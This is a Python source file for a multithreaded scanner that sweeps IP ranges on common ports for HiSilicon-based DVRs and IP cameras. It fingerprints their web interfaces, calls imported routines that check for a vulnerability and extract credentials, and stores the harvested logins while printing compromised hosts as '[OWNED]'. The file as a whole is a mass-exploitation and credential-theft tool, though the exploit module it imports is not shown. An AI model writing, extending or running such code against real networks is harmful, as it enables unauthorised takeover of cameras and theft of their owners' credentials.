import socket
import threading
import queue
import time
import requests
import urllib3
from concurrent.futures import ThreadPoolExecutor, as_completed

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

from exploit import check_vulnerable, exploit_get_credentials
from database import add_camera, add_scan_result, update_camera_info

# Known HiSilicon DVR HTTP response signatures
SCAN_SIGNATURES = [
    b'AppName="Hipcam"',
    b'AppName="NetDVR"',
    b'hi3516',
    b'hi3518',
    b'hi3519',
    b'hi3520',
    b'hi3531',
    b'hi3536',
    b'WEB SERVICE',
    b'DVR_ID',
    b'camera',
    b'XmWeb',
    b'NetSurveillance',
    b'DVR/NVR',
    b'IPCamera',
]

SCAN_HEADERS = {
    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
    'Accept': '*/*',
}

class Scanner:
    def __init__(self, callback=None):
        self.callback = callback  # (event_type, data) for UI updates
        self.running = False
        self.threads = []
        self.stats = {'total': 0, 'alive': 0, 'vulnerable': 0, 'owned': 0}
        self.lock = threading.Lock()
        self.target_queue = queue.Queue()

    def _emit(self, event_type, data):
        if self.callback:
            try:
                self.callback(event_type, data)
            except:
                pass

    def _is_alive(self, ip, port, timeout=2):
        """Quick TCP check"""
        try:
            sock = socket.create_connection((ip, port), timeout=timeout)
            sock.close()
            return True
        except:
            return False

    def _is_camera_http(self, ip, port, timeout=3):
        """Check if HTTP response looks like a camera/DVR"""
        try:
            url = f'http://{ip}:{port}/'
            resp = requests.get(url, headers=SCAN_HEADERS, timeout=timeout, verify=False, allow_redirects=True)
            content = resp.content[:3000]
            for sig in SCAN_SIGNATURES:
                if sig.lower() in content.lower():
                    return True, resp.headers.get('Server', '')
            if resp.status_code == 401 and 'realm' in resp.headers.get('WWW-Authenticate', '').lower():
                return True, resp.headers.get('Server', '')
        except:
            pass
        return False, ''

    def _scan_single(self, ip, port):
        """Full scan of single target"""
        with self.lock:
            self.stats['total'] += 1
        self._emit('progress', dict(self.stats))

        # Step 1: TCP alive check
        if not self._is_alive(ip, port):
            return

        with self.lock:
            self.stats['alive'] += 1
        self._emit('alive', {'ip': ip, 'port': port})

        # Step 2: Quick HTTP fingerprint (non-blocking - just for info)
        is_cam, server = self._is_camera_http(ip, port)

        # Step 3: ALWAYS try vulnerability check regardless of HTTP fingerprint
        result = check_vulnerable(ip, port, timeout=8)
        add_scan_result(ip, port, 1 if result['vulnerable'] else 0, str(result.get('info', {})))

        if result['vulnerable']:
            with self.lock:
                self.stats['vulnerable'] += 1
            self._emit('vulnerable', {'ip': ip, 'port': port, 'model': result.get('model', ''), 'info': result.get('info', {})})

            # Step 4: Extract credentials
            creds = exploit_get_credentials(ip, port)
            if creds:
                # Take best credential (prefer non-default if available)
                best = creds[0]
                for c in creds:
                    if c.get('source') != 'defaults':
                        best = c
                        break
                add_camera(
                    ip=ip, port=port,
                    username=best.get('username', ''),
                    password=best.get('password', ''),
                    model=result.get('model', ''),
                    firmware=result.get('info', {}).get('firmware', ''),
                    serial=result.get('info', {}).get('serial', ''),
                    notes=best.get('source', ''),
                )
                with self.lock:
                    self.stats['owned'] += 1
                self._emit('owned', {'ip': ip, 'port': port, 'credentials': [best]})

    def _worker(self):
        """Thread worker processing the queue"""
        while self.running:
            try:
                ip, port = self.target_queue.get(timeout=0.5)
                self._scan_single(ip, port)
                self.target_queue.task_done()
            except queue.Empty:
                continue
            except Exception as e:
                self._emit('error', {'error': str(e)})

    def generate_ips(self, cidr_ranges, ports=None):
        """Generate list of IP:port targets from CIDR ranges"""
        if ports is None:
            ports = [80, 8080, 443, 8443, 554, 8000, 81, 88, 8888, 37777]

        for cidr in cidr_ranges:
            base_ip, mask = cidr.split('/')
            mask = int(mask)
            base_parts = list(map(int, base_ip.split('.')))
            host_bits = 32 - mask
            num_hosts = 2 ** host_bits

            # Convert base IP to integer
            base_int = (base_parts[0] << 24) | (base_parts[1] << 16) | (base_parts[2] << 8) | base_parts[3]
            # Mask off host bits
            base_int = base_int & (~((1 << host_bits) - 1))

            for offset in range(1, min(num_hosts, 254)):  # Skip network and broadcast, limit per range
                host_int = base_int + offset
                ip = f'{(host_int >> 24) & 0xFF}.{(host_int >> 16) & 0xFF}.{(host_int >> 8) & 0xFF}.{host_int & 0xFF}'
                for port in ports:
                    self.target_queue.put((ip, port))

    def add_targets(self, targets):
        """Add list of (ip, port) tuples"""
        for t in targets:
            self.target_queue.put(t)

    def start(self, threads=50):
        """Start scanning with specified thread count"""
        self.running = True
        self.threads = []
        for _ in range(threads):
            t = threading.Thread(target=self._worker, daemon=True)
            t.start()
            self.threads.append(t)
        self._emit('status', 'Scanning started')

    def stop(self):
        """Stop all scanning"""
        self.running = False
        for t in self.threads:
            t.join(timeout=2)
        self._emit('status', 'Scanning stopped')

    def get_stats(self):
        return dict(self.stats)


# Standalone usage
if __name__ == '__main__':
    import sys
    from database import init_db
    init_db()

    def print_callback(event, data):
        if event == 'vulnerable':
            print(f'[VULN] {data["ip"]}:{data["port"]} - {data.get("model", "Unknown")}')
        elif event == 'owned':
            print(f'[OWNED] {data["ip"]}:{data["port"]} - Creds: {data["credentials"]}')
        elif event == 'alive':
            print(f'[ALIVE] {data["ip"]}:{data["port"]}')

    scanner = Scanner(callback=print_callback)

    if len(sys.argv) > 1:
        targets = []
        for arg in sys.argv[1:]:
            if '/' in arg:
                scanner.generate_ips([arg])
            else:
                targets.append((arg, 80))
        if targets:
            scanner.add_targets(targets)
        scanner.start(threads=20)
        try:
            while True:
                time.sleep(1)
        except KeyboardInterrupt:
            scanner.stop()
            print(f'\nStats: {scanner.get_stats()}')
    else:
        print('Usage: python scanner.py <CIDR|IP> [CIDR|IP...]')
        print('Example: python scanner.py 192.168.1.0/24 10.0.0.1')
